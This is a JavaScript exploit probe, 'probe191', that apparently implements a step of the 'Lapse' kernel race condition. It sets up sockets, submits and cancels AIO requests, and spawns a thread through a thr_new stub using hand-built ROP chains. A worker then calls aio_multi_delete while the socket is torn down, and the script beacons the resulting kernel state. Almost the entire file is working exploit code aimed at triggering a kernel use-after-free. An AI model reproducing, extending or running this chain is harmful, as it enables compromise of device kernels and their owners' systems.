// probe191 — same as probe189, worker targets the FIRST sub-request (ids[0]).
//
// Adds the Lapse race's worker to the validated Stage 1 setup:
//   round 0: socketpair(release) + listen socket
//   round 1: build worker chain; bind / getsockname / listen
//   round 2: client socket
//   round 3: connect / accept / SO_LINGER
//   round 4: aio_submit(MULTI_READ) / cancel / poll / close(client); thr_new
//   round 5: write(release) / sched_yield / suspend / poll(req_addr) /
//            TCP_INFO / resume
//
// Worker: read(release) -> aio_multi_delete(ids[1], 1, del_errs+4) -> done=1
//         -> thr_exit(0)
//
// Expected: del=0x0 (worker delete succeeded), poll=0x80020003 (ESRCH),
// tcp_state != 4 (the delete dropped the socket ref and the linger RST
// landed), done=0x1, sus=0x0, res=0x0.
const p191_SYS_SOCKET = 0x61;
const p191_SYS_SOCKETPAIR = 0x87;
const p191_SYS_BIND = 0x68;
const p191_SYS_CONNECT = 0x62;
const p191_SYS_ACCEPT = 0x1e;
const p191_SYS_LISTEN = 0x6a;
const p191_SYS_GETSOCKNAME = 0x20;
const p191_SYS_SETSOCKOPT = 0x69;
const p191_SYS_GETSOCKOPT = 0x76;
const p191_SYS_CLOSE = 6;
const p191_SYS_READ = 0x3;
const p191_SYS_WRITE = 0x4;
const p191_SYS_NANOSLEEP = 0xf0;
const p191_SYS_THR_EXIT = 0x1af;
const p191_SYS_SUSPEND = 0x278;
const p191_SYS_RESUME = 0x279;
const p191_SYS_SCHED_YIELD = 0x14b;
const p191_SYS_AIO_SUBMIT = 0x29d;
const p191_SYS_AIO_CANCEL = 0x29a;
const p191_SYS_AIO_POLL = 0x298;
const p191_SYS_AIO_DELETE = 0x296;
const p191_AF_INET = 2;
const p191_AF_UNIX = 1;
const p191_SOCK_STREAM = 1;
const p191_SOL_SOCKET = 0xffff;
const p191_SO_LINGER = 0x80;
const p191_IPPROTO_TCP = 6;
const p191_TCP_INFO = 0x20;
const p191_AIO_MULTI_READ = 0x1001;
const p191_THR_NEW_STUB = 0x1d470;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p191_server = 0;
let p191_linger = 0;
let p191_reqs = 0;
let p191_ids = 0;
let p191_errors = 0;
let p191_info = 0;
let p191_info_len = 0;
let p191_addr_len = 0;
let p191_release = 0;
let p191_del_errs = 0;
let p191_poll_err = 0;
let p191_done = 0;
let p191_ctid = 0;
let p191_ptid = 0;
let p191_param = 0;
let p191_tstack = 0;
let p191_tls = 0;
let p191_sus = 0;
let p191_res = 0;
let p191_listen = 0;
let p191_client = 0;
let p191_conn = 0;
let p191_ts20 = 0;
let p191_src = 0;

function p191_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p191_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p191_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function p191_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p191_tid_call(T, syscall, dst) {
  return [
    T.pop_rdi, p191_ctid,
    T.mov_rax_ptr_rdi, T.mov_rdi_rax,
    T.pop_rax, syscall,
    T.syscall_wrapper,
    T.pop_rdi, dst, T.store_rax,
  ];
}

function poc_prepare() {
  p191_server = malloc(16);
  p191_linger = malloc(8);
  p191_reqs = malloc(0x28 * 3);
  p191_ids = malloc(4 * 3);
  p191_errors = malloc(4 * 3);
  p191_info = malloc(0x100);
  p191_info_len = malloc(4);
  p191_addr_len = malloc(4);
  p191_release = malloc(8);
  p191_del_errs = malloc(8);
  p191_poll_err = malloc(4);
  p191_done = malloc(8);
  p191_ctid = malloc(8);
  p191_ptid = malloc(8);
  p191_param = malloc(0x68);
  p191_tstack = malloc(0x800);
  p191_tls = malloc(0x1000);
  p191_sus = malloc(8);
  p191_res = malloc(8);
  p191_ts20 = malloc(0x10);
  p191_src = malloc(8);

  write8(p191_server, 0);
  write8(p191_server + 1, p191_AF_INET);
  write16(p191_server + 2, 0);
  write32(p191_server + 4, 0x0100007f);
  write32(p191_linger, 1);
  write32(p191_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write32(p191_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p191_ids + i * 4, 0);
    write32(p191_errors + i * 4, 0);
  }
  for (let i = 0; i < 0x100; i++) write8(p191_info + i, 0);
  write32(p191_info_len, 0x100);
  write32(p191_addr_len, 16);
  write64(p191_release, 0);
  write64(p191_del_errs, 0);
  write32(p191_poll_err, 0);
  write64(p191_done, 0);
  write64(p191_ctid, 0);
  write64(p191_ptid, 0);
  write64(p191_sus, 0);
  write64(p191_res, 0);
  write64(p191_ts20, 0);
  write64(p191_ts20 + 8, 20000000);
  write8(p191_src, 0x41);

  globalThis.PROBE_OUTPUTS = [];
}

function p191_build_worker(T, read_fd) {
  const H = p191_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  // read(read_fd, info, 1)  (blocks until the main writes)
  pair(T.pop_rax, p191_SYS_READ);
  pair(T.pop_rdi, read_fd);
  pair(T.pop_rsi, p191_info);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // aio_multi_delete(ids+8, 1, del_errs+4)
  pair(T.pop_rax, p191_SYS_AIO_DELETE);
  pair(T.pop_rdi, p191_ids);
  pair(T.pop_rsi, 1);
  pair(T.pop_rdx, p191_del_errs + 4);
  q(T.syscall_wrapper);
  // done = 1
  pair(T.pop_rax, 1);
  pair(T.pop_rdi, p191_done);
  q(T.store_rax);
  // thr_exit(0)
  pair(T.pop_rax, p191_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p191_param + i, 0);
  write64(p191_param + 0x00, T.pop_rax);
  write64(p191_param + 0x08, 0);
  write64(p191_param + 0x10, p191_tstack);
  write64(p191_param + 0x18, 0x400);
  write64(p191_param + 0x20, p191_tls);
  write64(p191_param + 0x28, 0);
  write64(p191_param + 0x30, p191_ctid);
  write64(p191_param + 0x38, p191_ptid);
  write32(p191_param + 0x40, 0);
  write64(p191_param + 0x48, 0);
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const base = native_context.stage.backing;

  if (round === 0) {
    return [
      { rax: p191_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p191_AF_UNIX, p191_SOCK_STREAM, 0, p191_release], tag: 'release_pair' },
      { rax: p191_SYS_SOCKET, address: T.syscall_wrapper, args: [p191_AF_INET, p191_SOCK_STREAM, 0], tag: 'listen_sock' },
    ];
  }

  if (round === 1) {
    p191_listen = p191_prev(2);
    const read_fd = stage_view.getUint32(p191_release - base, true);
    p191_build_worker(T, read_fd);
    return [
      { rax: p191_SYS_BIND, address: T.syscall_wrapper, args: [p191_listen, p191_server, 16], tag: 'bind' },
      { rax: p191_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p191_listen, p191_server, p191_addr_len], tag: 'getsockname' },
      { rax: p191_SYS_LISTEN, address: T.syscall_wrapper, args: [p191_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p191_SYS_SOCKET, address: T.syscall_wrapper, args: [p191_AF_INET, p191_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p191_client = p191_prev(1);
    return [
      { rax: p191_SYS_CONNECT, address: T.syscall_wrapper, args: [p191_client, p191_server, 16], tag: 'connect' },
      { rax: p191_SYS_ACCEPT, address: T.syscall_wrapper, args: [p191_listen, 0, 0], tag: 'accept' },
      { rax: p191_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p191_client, p191_SOL_SOCKET, p191_SO_LINGER, p191_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p191_conn = p191_prev(2);
    write32(p191_reqs + 2 * 0x28 + 0x20, p191_client);
    return [
      { rax: p191_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p191_AIO_MULTI_READ, p191_reqs, 3, 3, p191_ids], tag: 'aio_submit' },
      { rax: p191_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p191_ids, 3, p191_errors], tag: 'aio_cancel' },
      { rax: p191_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p191_ids, 3, p191_errors], tag: 'aio_poll' },
      { rax: p191_SYS_CLOSE, address: T.syscall_wrapper, args: [p191_client], tag: 'close_client' },
      { address: Number(T.errno_fn) - OFFSETS.lk_errno + p191_THR_NEW_STUB, args: [p191_param, 0x68], tag: 'thr_new' },
      { rax: p191_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p191_ts20, 0], tag: 'warmup20' },
    ];
  }

  const write_fd = stage_view.getUint32(p191_release - base + 4, true);
  write32(p191_info_len, 0x100);
  write32(p191_poll_err, 0);
  return [
    { rax: p191_SYS_WRITE, address: T.syscall_wrapper, args: [write_fd, p191_src, 1], tag: 'release' },
    { rax: p191_SYS_SCHED_YIELD, address: T.syscall_wrapper, args: [], tag: 'yield' },
    { raw: p191_tid_call(T, p191_SYS_SUSPEND, p191_sus), tag: 'suspend' },
    { rax: p191_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p191_ids, 1, p191_poll_err], tag: 'poll_req' },
    { rax: p191_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p191_conn, p191_IPPROTO_TCP, p191_TCP_INFO, p191_info, p191_info_len], tag: 'tcp_info' },
    { raw: p191_tid_call(T, p191_SYS_RESUME, p191_res), tag: 'resume' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P191',
    `listen=${p191_listen}|client=${p191_client}|conn=${p191_conn}|ids=${p191_u32(p191_ids).toString(16)},${p191_u32(p191_ids + 4).toString(16)},${p191_u32(p191_ids + 8).toString(16)}|errs=${p191_u32(p191_errors).toString(16)},${p191_u32(p191_errors + 4).toString(16)},${p191_u32(p191_errors + 8).toString(16)}|del=0x${p191_u32(p191_del_errs).toString(16)},0x${p191_u32(p191_del_errs + 4).toString(16)}|poll=0x${p191_u32(p191_poll_err).toString(16)}|tcp_state=${p191_u32(p191_info)}|done=0x${p191_u64(p191_done).toString(16)}|sus=0x${p191_u64(p191_sus).toString(16)}|res=0x${p191_u64(p191_res).toString(16)}`,
  );
}
